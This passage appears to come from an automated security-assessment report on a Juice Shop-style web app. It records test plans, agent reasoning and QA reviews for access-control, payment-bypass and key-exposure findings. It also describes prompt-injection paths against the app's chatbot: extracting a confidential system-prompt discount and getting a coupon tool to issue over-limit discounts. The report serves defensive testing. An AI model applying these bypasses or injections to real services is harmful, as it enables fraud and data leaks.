DELETE /api/BasketItems/:id was not separately tested but shares the same route/handler pattern per the finding description; GET cross-access alone suffices to confirm the access-control break.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 9 (observed). account-1 (owner) created basket item id=10 under BasketId=2 (own basket) and read it back successfully, establishing the baseline record.
QA interpretation from review 1. Step 11 (observed). account-2, a different authenticated account not owning basket 2, retrieved the identical item id=10 (same body_sha256 as account-1's and anonymous-rejected reads), demonstrating GET lacks an ownership check.
QA interpretation from review 1. Step 10 (open). Anonymous GET correctly returned 401, showing authentication alone is enforced, but this does not address whether authorization (ownership) is enforced, which is the actual hypothesis under test.

The finding claims both GET and DELETE on /api/BasketItems/:id lack ownership checks, but the experiment only exercised the GET path (steps 9-11). No DELETE by a non-owning account was attempted against account-1's basket item id=10 to confirm the delete route is equally exploitable.
Follow-up question: Can you run DELETE /api/BasketItems/10 as account-2 (non-owner) and confirm it succeeds (200/204) and the item is actually removed, to support the DELETE half of the scenario?

The proposed verdict is marked inconclusive citing 'no cited write of the owner carries the marker', but the BasketItems schema has no free-text field to carry the vrf marker; the write was instead uniquely identified by its returned id=10 and timestamps, and the subsequent reads by account-1, anonymous, and account-2 all match that same id/body hash. This appears to be a schema limitation rather than a genuine gap in the proof.
Follow-up question: Given BasketItems records have no field to embed a verification marker, is matching on the unique created id/timestamp returned at write time (as done here) an acceptable substitute for the marker requirement, or is another record shape available that could carry it?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-128"></a>
<details>
<summary>T-128: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-135"></a>
<details>
<summary>T-135: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 7
  path: /rest/deluxe-membership
  hypothesis: The deluxe role is granted to the authenticated user's own account via POST /rest/deluxe-membership
    with UserId identifying the record, bypassing the wallet/card payment check when paymentMode is set to neither;
    verified by reading deluxe membership status via GET /rest/deluxe-membership before and after.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: a confirmed verdict must cite at least two steps in proof_steps. Agent's claim: The source at routes/deluxe.ts shows that when paymentMode is neither 'wallet' nor 'card', no payment validation branch executes, yet the user role is still updated to deluxe. This was verified at runtime: account-1 POSTed paymentMode set to an arbitrary non-wallet/non-card value and received a 200 success response confirming deluxe membership was granted ('Congratulations! You are now a deluxe member!') without any wallet debit or card validation occurring.
```

**Other observations** (not verified)

```text
The access-control cross-identity proof harness expected a record-identifier write pattern (PUT/PATCH on a record id) which does not match this finding's nature: a self-service role escalation via a missing payment-method check, not a cross-account IDOR.
Step 8 directly demonstrates the vulnerable code path: POSTing a paymentMode value outside {'wallet','card'} immediately elevates the authenticated account to deluxe without any payment having occurred, matching the exact logic flaw at routes/deluxe.ts:43.
Prerequisite read: GET /rest/deluxe-membership, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source at routes/deluxe.ts shows the wallet and card branches are both skipped when paymentMode is neither, yet the role update and token reissue run unconditionally afterward.
QA interpretation from review 1. Step 8 (observed). account-1 POSTed a paymentMode value outside wallet/card and received 200 with 'Congratulations! You are now a deluxe member!', matching the hypothesized bypass effect at the input/effect level.
QA interpretation from review 1. Step 9 (open). The follow-up GET /rest/deluxe-membership still returned membershipCost (customer-status response) rather than the 'already deluxe' message, leaving open whether the session/role change was durably confirmed in the format the proof contract required.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-136"></a>
<details>
<summary>T-136: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-137"></a>
<details>
<summary>T-137: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /api/Hints/:id
  hypothesis: PUT /api/Hints/:id is unguarded and any account can modify a hint record it does not own
```

**Test agent's explanation** (not proof)

```text
The access-control proof for this finding requires creating a marked hint record via the evidenced preparation route POST /api/Hints as the owner account. Source confirms (search_source step 6, server.ts:406) that this route is registered with security.denyAll(), and runtime testing (step 3 and step 5) confirms POST /api/Hints is rejected with 401 for account-1 regardless of content-type (json or form). No account role is permitted to create a hint record, so the test resource required by the plan cannot be created, and the full cross-identity-contrast proof (create as owner with marker, read back, cross-account PUT with second_marker, owner re-read) cannot be executed. Hints are also global/shared records with no per-account ownership field, so the owner-vs-other-account framing of this proof method does not map cleanly onto this resource even if creation were possible. Without an evidenced way to create or legitimately claim ownership of a hint record under this run's scope and write-permission rules, I cannot complete the required proof steps. This is a missing prerequisite, not a negative finding about the PUT route's guard itself.
```

**Other observations** (not verified)

```text
POST /api/Hints is denied for all identities (security.denyAll() at server.ts:406), blocking the evidenced preparation route needed to create a marked test resource for the cross-identity-contrast proof.
Hints are global challenge metadata records (ChallengeId/order fields observed in GET /api/Hints, step 4) with no visible per-user ownership field, so the owner/other-account framing may not strictly apply to this resource type.
Prerequisite read: GET /api/Hints, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). Source confirms POST /api/Hints is registered with security.denyAll(), blocking the only evidenced route to create a marked hint record needed for the cross-identity proof.
QA interpretation from review 1. Step 3 (observed). Runtime POST /api/Hints with account-1 returns 401 regardless of content-type, corroborating the denyAll guard and confirming no account can create the fixture record.
QA interpretation from review 1. Step 7 (open). Attempt to prepare the fixture as admin-1 was refused as outside the accepted test-resource owner scope, leaving no permitted path to create a hint record for the owner-vs-other-account proof.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-108"></a>
<details>
<summary>T-108: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
This finding concerns an LLM system prompt containing a confidential discount policy that could be extracted via prompt injection (CWE-200, LLM07). The only sanctioned proof method (plan_test access-control, cross-identity-contrast) requires a GET request, but the finding's endpoint is POST /rest/chat, and direct http_request to it was refused by the controller as this is an exposure finding that must go through plan_test. Since plan_test only supports GET-based access comparisons and /rest/chat is POST-only, there is no permitted mechanism available to test this finding's actual vulnerability (prompt injection extracting confidential text), which is also not a classic access-control broken-object/privilege issue but depends on LLM behavior as noted in the finding's own unknowns. No request could be sent to the target to observe actual behavior.
```

**Other observations** (not verified)

```text
Source at routes/chat.ts:105 confirms a CONFIDENTIAL courtesy-discount instruction embedded in the system prompt text.
Attempting a direct POST to /rest/chat to test extraction was refused by the controller, which required the access-control plan_test flow instead.
plan_test for access-control requires a GET method hypothesis/path, incompatible with the POST-only /rest/chat endpoint, leaving no permitted path to exercise this finding.
Derived request: POST /rest/chat, resolved from the source before the test. Reason: server.ts:676 registers it for a handler of routes/chat.ts
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms the system prompt at routes/chat.ts:105 contains the CONFIDENTIAL 15% courtesy discount clause, matching the finding's claim.
QA interpretation from review 1. Step 2 (observed). Direct http_request to POST /rest/chat was refused by the controller; exposure findings must be routed through plan_test rather than ad hoc requests.
QA interpretation from review 1. Step 3 (open). plan_test access-control route requires GET and a cross-identity contrast; POST /rest/chat and the LLM-content-exposure nature of this finding do not fit that proof form, leaving the actual extraction/behavioral hypothesis untested and the result properly inconclusive.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-109"></a>
<details>
<summary>T-109: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/whoami
  hypothesis: whoami requires a signed-in session; without credentials it should not return the same data as a signed-in
    account
```

**Test agent's explanation** (not proof)

```text
The access-control comparison (steps 2-4) shows whoami requires an authenticated session: the unauthenticated request did not receive the identical answer that account-1 received (length 11 vs withheld 118, and status differs from the control path's 500). Per the proof rules, a confirmed access-control verdict needs the unauthenticated request to receive an identical 2xx answer with content, which did not happen here, so the cross-identity-contrast proof required for this finding is not satisfied. No capability was available to inspect field-level contents of the signed-in response (body withheld, not JSON per read_response) or to test the JSONP callback parameter's effect on cross-origin exposure without exceeding available evidence routes. The finding's core claim (arbitrary field copying including password hash, JSONP cross-origin leak) was not demonstrated by any executed request.
```

**Other observations** (not verified)

```text
Unauthenticated whoami returned a short, non-identical body (length 11) compared to the authenticated account-1 response (length 118), suggesting the endpoint does differentiate by session rather than exposing identical data without credentials.
Body contents were withheld/redacted in recorded evidence, preventing field-level confirmation of sensitive data (e.g., password hash) in the response.
JSONP callback behavior was not tested due to lack of an evidenced route/parameter distinct from the declared whoami GET.
Experiment without proof: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it
Derived request: GET /rest/user/whoami, resolved from the source before the test. Reason: server.ts:637 registers it for a handler of routes/currentUser.ts
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (open). Signed-in account-1 response to whoami was 200/118 bytes but body was withheld, so no field-level content (e.g., password hash) was actually verified.
QA interpretation from review 1. Step 3 (observed). Unauthenticated request to whoami returned {"user":{}} (11 bytes), establishing that no session yields no data, but not confirming or refuting the field-copy/JSONP claim.
QA interpretation from review 2. Step 2 (open). Signed-in whoami response body was withheld from this agent, so field-level content (e.g. password hash presence) could not be inspected to support the core claim.
QA interpretation from review 2. Step 3 (observed). Unauthenticated whoami returned an empty object {"user":{}} rather than the identical signed-in response, so the access-control comparison did not demonstrate a leak.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-134"></a>
<details>
<summary>T-134: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms generateCoupon tool (routes/chat.ts:177-183) enforces no server-side maximum discount - the 10% cap and damaged-order conditions exist only as system-prompt text, matching the finding. However, runtime exploitation requires the LLM backend to process a prompt-injection message and call the tool; the backend is unreachable (ECONNREFUSED 127.0.0.1:11434), so no live tool-call response confirming an over-limit discount could be obtained. This is a missing runtime prerequisite (LLM API unavailable in this environment), not a negative finding - the vulnerable code path is confirmed by source but cannot be exercised end-to-end here.
```

**Other observations** (not verified)

```text
routes/chat.ts generateCoupon tool execute() calls security.generateCoupon(discount) with no bound/clamp on discount, contradicting only the system prompt text's '10% maximum' and damaged-order conditions.
Attempts to invoke /rest/chat to trigger prompt injection failed due to LLM backend connection refusal (127.0.0.1:11434), blocking runtime proof.
Runtime prerequisite The chat LLM backend must be reachable to invoke tool calls like generateCoupon; the test requires a live LLM API call to exploit the prompt injection and this instead failed with a connection error: observed (recorded steps [5]).
Derived request: POST /rest/chat, resolved from the source before the test. Reason: server.ts:676 registers it for a handler of routes/chat.ts
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). Source at routes/chat.ts:177-184 confirms generateCoupon tool's execute() calls security.generateCoupon(discount) directly with no server-side maximum-discount check; the 'maximum 10' text is only a schema description comment, matching the finding's claim that the 10% cap exists solely in prompt/description text.
QA interpretation from review 1. Step 5 (open). Attempt to exercise the prompt-injection path end-to-end failed with ECONNREFUSED to the local LLM backend (127.0.0.1:11434), so no live tool-call response demonstrating an over-limit coupon could be captured in this environment.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-012"></a>
<details>
<summary>T-012: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/memories
  hypothesis: POST /rest/memories trusts req.body.UserId instead of session identity, letting account-1 create a
    memory attributed to account-2; GET /rest/memories returns all memories including UserId so this is visible
    without per-user filtering.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: declare a hypothesis and cite a reference plus a fresh test attempt. Agent's claim: Source review of lib/insecurity.ts:175 (appendUserId) shows this middleware runs before addMemory and unconditionally overwrites req.body.UserId with the authenticated session user's id (authenticatedUsers.tokenMap[token].data.id), discarding whatever UserId the client sent. This directly contradicts the finding's premise that req.body.UserId from the attacker is trusted. The only live write attempt (step 3) could not even reach addMemory because ensureFileIsPassed rejected the request for lacking a real multipart file, and the controller budget is now exhausted (1 remaining decision) so a fresh multipart-file write to complete the cross-identity proof cannot be performed. No successful write was achieved to demonstrate cross-account record creation, and the registered middleware chain for POST /rest/memories shows the UserId is server-assigned, not attacker-controlled, so the described horizontal privilege escalation does not hold for this route as coded.
```

**Other observations** (not verified)

```text
appendUserId() middleware forcibly sets req.body.UserId from the session token's decoded user id before addMemory runs, which would prevent the claimed attack even if a valid multipart request were sent.
Derived request: POST /rest/memories, resolved from the source before the test. Reason: server.ts:342 registers it for a handler of routes/memory.ts
Derived request: GET /rest/memories, resolved from the source before the test. Reason: server.ts:668 registers it for a handler of routes/memory.ts
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 8 (observed). Source of lib/insecurity.ts confirms appendUserId() unconditionally overwrites req.body.UserId with the session token's own id before addMemory runs, which would neutralize the described override if actually invoked on this route.
QA interpretation from review 1. Step 3 (open). The attempted write only sent a caption field without a real image file, so it was rejected by ensureFileIsPassed (400) before reaching appendUserId; the override was never exercised by an actual request, leaving the runtime behavior unconfirmed.
QA interpretation from review 2. Step 3 (open). The write attempt failed with 400 'File is not passed' because no real multipart image file was supplied, so the request never reached appendUserId/addMemory, leaving the core cross-account write unobserved.
QA interpretation from review 2. Step 8 (observed). Source at lib/insecurity.ts:175 shows appendUserId() overwrites req.body.UserId with the session token's own id before addMemory runs, which if confirmed at runtime would mean the client-supplied UserId is discarded, contradicting the finding's premise for this route.

The only write attempt (step 3) omitted a real multipart 'image' file part, so it failed ensureFileIsPassed with 400 before ever reaching security.appendUserId() or addMemory(). The agent's conclusion rests entirely on static reading of lib/insecurity.ts:175, not on an actual observed request/response showing which UserId a created memory record carries. Source code can show appendUserId overwrites req.body.UserId, but without a successful end-to-end write and a GET /rest/memories confirmation, the runtime behavior for this exact route is not verified by a test attempt.
Follow-up question: With a genuine multipart image file attached plus the marker caption, does POST /rest/memories as account-1 (claiming account-2's UserId) succeed, and does the resulting record (per GET /rest/memories) show account-1's own UserId (confirming server-side override) or account-2's UserId (confirming the attacker-controlled override)?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-049"></a>
<details>
<summary>T-049 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /encryptionkeys/jwt.pub
  hypothesis: Encryption key files are served without authentication; unauthenticated request should get identical
    file as a signed-in account would.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Only jwt.pub was exercised for this variant; by source inspection (step 1) the same unauthenticated path applies to any filename passed to this handler, so the lack of auth is a property of the route, not of this specific file.
Experiment proof held: steps 3, 4, 5
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). Anonymous GET /encryptionkeys/jwt.pub returned 200 with the RSA public key content, 248 bytes, identical to the authenticated account-1 response in step 3.
QA interpretation from review 1. Step 5 (open). A non-existent file path returned 404, establishing only that path existence varies; it does not establish that other directory entries (private keys, logs, quarantine files) are themselves sensitive or exposed, since none were fetched.
QA interpretation from review 2. Step 4 (observed). Unauthenticated GET to /encryptionkeys/jwt.pub returned 200 with the RSA public key content, identical to the authenticated request in step 3, establishing that no authentication gate exists on this route for this file.
QA interpretation from review 2. Step 4 (open). The exposed file is the public verification key, not a private key, log, or quarantine file; whether truly sensitive content (private keys, logs, quarantine files) is similarly exposed remains unverified.

The only concrete evidence (steps 3-5) demonstrates anonymous access to /encryptionkeys/jwt.pub, which is the RSA public key half of an asymmetric keypair used to verify JWT signatures. Public keys are intended to be distributable and verifying them does not protect any secret; serving this specific file anonymously does not contradict the application's intended authorization model, undermining the assumed restriction for this concrete path.
Follow-up question: Can the test request a private key file (e.g. a .key or .pem private key, if present under encryptionkeys/) rather than the public verification key, to show that genuinely sensitive material is exposed, rather than a file whose exposure is by design non-sensitive?

The finding also claims exposure of /support/logs/:file and /ftp/quarantine/:file content, but no request was made to either of those routes in this proof; only /encryptionkeys/:file was tested.
Follow-up question: Can a request to /support/logs/:file or /ftp/quarantine/:file (with a known existing filename) be made to confirm the same unauthenticated-access pattern extends to those routes as claimed?
```

</details>
<details>
<summary>T-049 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /encryptionkeys/jwt.pub
  hypothesis: The /encryptionkeys/jwt.pub file is served without authentication, exposing key material to unauthenticated
    callers.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Only the public key jwt.pub was demonstrated as retrievable; it is the RSA public verification key, not the private signing key. The finding describes the handler's lack of access control (any file by name, no allow-list/auth), which is confirmed regardless of which specific file was fetched.
Other finding routes (/support/logs/:file, /ftp/quarantine/:file) and directory listing were not tested here; they belong to other variants per the run instructions.
Experiment proof held: steps 5, 6, 7
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 6 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returns 200 with the RSA public key body, matching the authenticated account-1 response (step 5) in status and length.
QA interpretation from review 1. Step 7 (observed). A random nonexistent path under /encryptionkeys/ returns 404, establishing that the 200 for jwt.pub is not a generic catch-all response.
QA interpretation from review 1. Step 1 (open). Directory-listing behavior for /encryptionkeys/ could not be tested (refused as out of route scope), so the directory-listing exposure claim remains unverified by this test.

The only file demonstrated as exposed, jwt.pub, is the RSA PUBLIC key (per lib/insecurity.ts:20, paired with a private jwt.key used for signing). Public keys are designed to be distributed publicly for signature verification and their disclosure does not by itself constitute exposure of secret key material. The finding's severity rationale rests on exposure of 'key material' broadly, but the only tested artifact is not confidential.
Follow-up question: Was a private key file (e.g. jwt.key) or other genuinely secret artifact in encryptionkeys/ also confirmed retrievable anonymously, to support the claim that private/secret key material (not just the public key) is exposed?

The finding and proof_contract cover three routes: /encryptionkeys/:file, /support/logs/:file, and /ftp/quarantine/:file, plus directory-listing exposure. Only /encryptionkeys/jwt.pub was tested; no request was made against /support/logs/:file or /ftp/quarantine/:file, and directory listing itself was never exercised (step 1 to /encryptionkeys/ was refused as out of route scope).
Follow-up question: Can a comparison test be run against /support/logs/:file and /ftp/quarantine/:file (or documented as untestable) to support the confirmed verdict covering those routes, rather than extrapolating from the /encryptionkeys result alone?
```

</details>
<details>
<summary>T-049: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-041"></a>
<details>
<summary>T-041: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/BasketItems/:id
  hypothesis: PUT /api/BasketItems/:id lacks ownership check, allowing another user to modify a basket item they
    don't own by substituting its id.
```

**Test agent's explanation** (not proof)

```text
The owner (account-1) successfully created a basket item (id 9, BasketId 2) via POST /api/BasketItems and read it back (steps 4-5), establishing a marked test resource. However, the required cross-account PUT step could not be completed within the write/marker constraints: the plan's second_marker (an alphanumeric string) cannot be placed in the only mutable field (quantity), which is strictly numeric and capped at 5 items per product (observed in step 9's 400 response), and every attempt to carry the marker in a field consistent with VER-014 was rejected either by the marker requirement or the quantity cap. The control also blocked sending the cross-account PUT with a plain small quantity since it would not carry the finding's marker. As a result, the write-read-write-read proof chain required for a confirmed or not-reproducible/blocked-by-control verdict could not be completed within the available request budget (1 remaining). The source-level hypothesis (missing ownership check at basketItems.ts:68) remains unverified at runtime.
```

**Other observations** (not verified)

```text
Owner successfully created and read back a basket item (step 4,5) confirming the POST/GET chain works for proof setup.
Quantity field is capped at 5 per product, preventing the alphanumeric second_marker from being embedded as required by the access-control proof protocol.
Budget constraints (1 remaining request action) prevented further attempts to find an alternative field or encoding to carry the marker in the cross-account PUT.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (open). Cross-account PUT with large marker-as-quantity was refused by the test harness pending a fresh owner read with the marker, which was never completed because quantity validation blocked embedding the marker.
QA interpretation from review 1. Step 9 (observed). POST with marker string as quantity was rejected by a 5-item quantity cap, showing quantity is bounded 1-5, but this doesn't preclude using an in-range quantity value as a smaller, still-distinguishable marker for the ownership test.
QA interpretation from review 2. Step 4 (observed). Owner (account-1) created basket item id 9 under BasketId 2 with marker, establishing the test record.
QA interpretation from review 2. Step 5 (observed). Owner read back item 9, confirming the marked record existed prior to any cross-account attempt.
QA interpretation from review 2. Step 6 (open). Cross-account PUT by account-2 was refused by the harness because the owner's marker-read step wasn't satisfied in the required sequence, preventing a controlled confirm/refute of cross-account write.
QA interpretation from review 2. Step 9 (observed). Marker value exceeded the 5-item-per-product cap, showing the chosen marker could not be carried in the only mutable numeric field; subsequent attempts to use small in-range quantities were also refused by VER-014 for lacking the marker.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-064"></a>
<details>
<summary>T-064: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: declare a hypothesis and cite a reference plus a fresh test attempt. Agent's claim: Source review (routes/passkey.ts:262, read at step 4) shows deleteCredential performs PasskeyModel.destroy({ where: { id: req.params.id, UserId: data.data.id } }) — the UserId of the authenticated session is included in the destroy filter, so the handler does enforce an ownership predicate contrary to the finding's claim. A DELETE attempt with a non-owned/non-existent id as account-1 (step 7) could not be completed with a valid marker since the route takes no body/value to carry one and naming another account's id would violate the write rules; no cross-account deletion of a resource could be demonstrated. Given the source already shows UserId scoping in the query, the described IDOR condition (no ownership predicate) does not hold, and no accessible write path exists to otherwise test it in an intrusive but VER-014-compliant way.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/passkey/credentials, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). Source of routes/passkey.ts deleteCredential shows PasskeyModel.destroy({where:{id:req.params.id, UserId: data.data.id}}) — the authenticated user's id is included in the destroy filter, directly contradicting the finding's claim of a missing ownership predicate.
QA interpretation from review 1. Step 7 (open). A live cross-account delete attempt as account-1 against a non-owned id was refused by the write-marker rule (VER-014), so no dynamic confirmation of ownership scoping was completed; the conclusion rests on source review alone.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-069"></a>
<details>
<summary>T-069: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: The route POST /rest/web3/submitKey is confirmed registered without any auth middleware (server.ts:679) and returns byte-identical responses to an unauthenticated caller and to a signed-in account-1 (steps 4 and 6, same body_sha256), proving no authentication check gates this handler. However, reading the handler source (routes/checkKeys.ts) shows it only compares the submitted body field against a fixed mnemonic-derived private key to mark a static challenge flag solved; it reads no user-specific data, writes no record tied to any account, and exposes no sensitive resource per request. No access-control proof variant (owner/existing/reference/signed_in-GET) applies here since this is a stateless POST with no per-user record or identifiable resource to contrast across accounts, and the formal proof mechanisms require either a GET function-read or a record read-back, neither of which exists for this handler. The missing authentication is real but the downstream code neutralizes any sensitive-data or state-changing impact, matching the evidence_review_contradicted note in context.
```

**Other observations** (not verified)

```text
The handler in routes/checkKeys.ts only compares req.body.privateKey to a fixed wallet key derived from a hardcoded mnemonic and sets a global challenge-solved flag; it does not read or modify any per-user data.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Confirms route POST /rest/web3/submitKey registered with no auth middleware at server.ts:679, unlike neighboring routes using security.appendUserId()/isAuthorized().
QA interpretation from review 1. Step 4 (observed). Unauthenticated POST reaches the handler, returning a deterministic 401 (body_sha256 d8fc5101...).
QA interpretation from review 1. Step 6 (observed). Identical request sent as signed-in account-1 yields byte-identical response to the unauthenticated call, confirming no auth-based differential behavior.
QA interpretation from review 1. Step 5 (observed). Handler source (routes/checkKeys.ts) only compares the submitted body to a fixed mnemonic-derived key and flips a static flag; reads no per-user data and writes no account-scoped record, so no owner/existing/reference access-control proof form applies, supporting the inconclusive verdict.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-110"></a>
<details>
<summary>T-110: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /support/logs/access.log
  hypothesis: An unauthenticated GET to /support/logs/{file} returns the same log file content as a signed-in account,
    showing no auth is required and exposing server log data.
```

**Test agent's explanation** (not proof)

```text
Source confirms routes/logfileServer.ts:14 serves any file without slashes from logs/ with no auth check. However winston logger (lib/logger.ts) is configured only with a Console transport, no File transport, so no concrete log filename is evidenced in source. The only tested filename (access.log) returned identical 404 responses for account-1, unauthenticated, and a random control path, so no content disclosure was observed and the comparison yielded no proof. The prerequisite of a known existing log filename (normally obtained via the /support/logs directory listing, which is out of scope for this variant's declared route) could not be satisfied within allowed capabilities.
```

**Other observations** (not verified)

```text
Experiment without proof: the request as account-1 was not answered with content
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). Unauthenticated request for /support/logs/access.log returned 404 (ENOENT), identical to account-1 and random-path controls, showing this filename does not exist on the deployment rather than confirming or refuting the auth bypass.
QA interpretation from review 1. Step 9 (open). search_source for winston found lib/logger.ts configures winston transports but the agent did not read this file to determine if a concrete, guessable log filename is configured, leaving the prerequisite (a valid existing filename) unresolved despite available evidence.
QA interpretation from review 2. Step 12 (observed). lib/logger.ts only configures a Console transport, no File transport, confirming no source-derivable concrete log filename exists to satisfy the prerequisite.
QA interpretation from review 2. Step 6 (observed). Unauthenticated request for access.log returned 404 ENOENT, showing the guessed filename does not exist in this deployment.
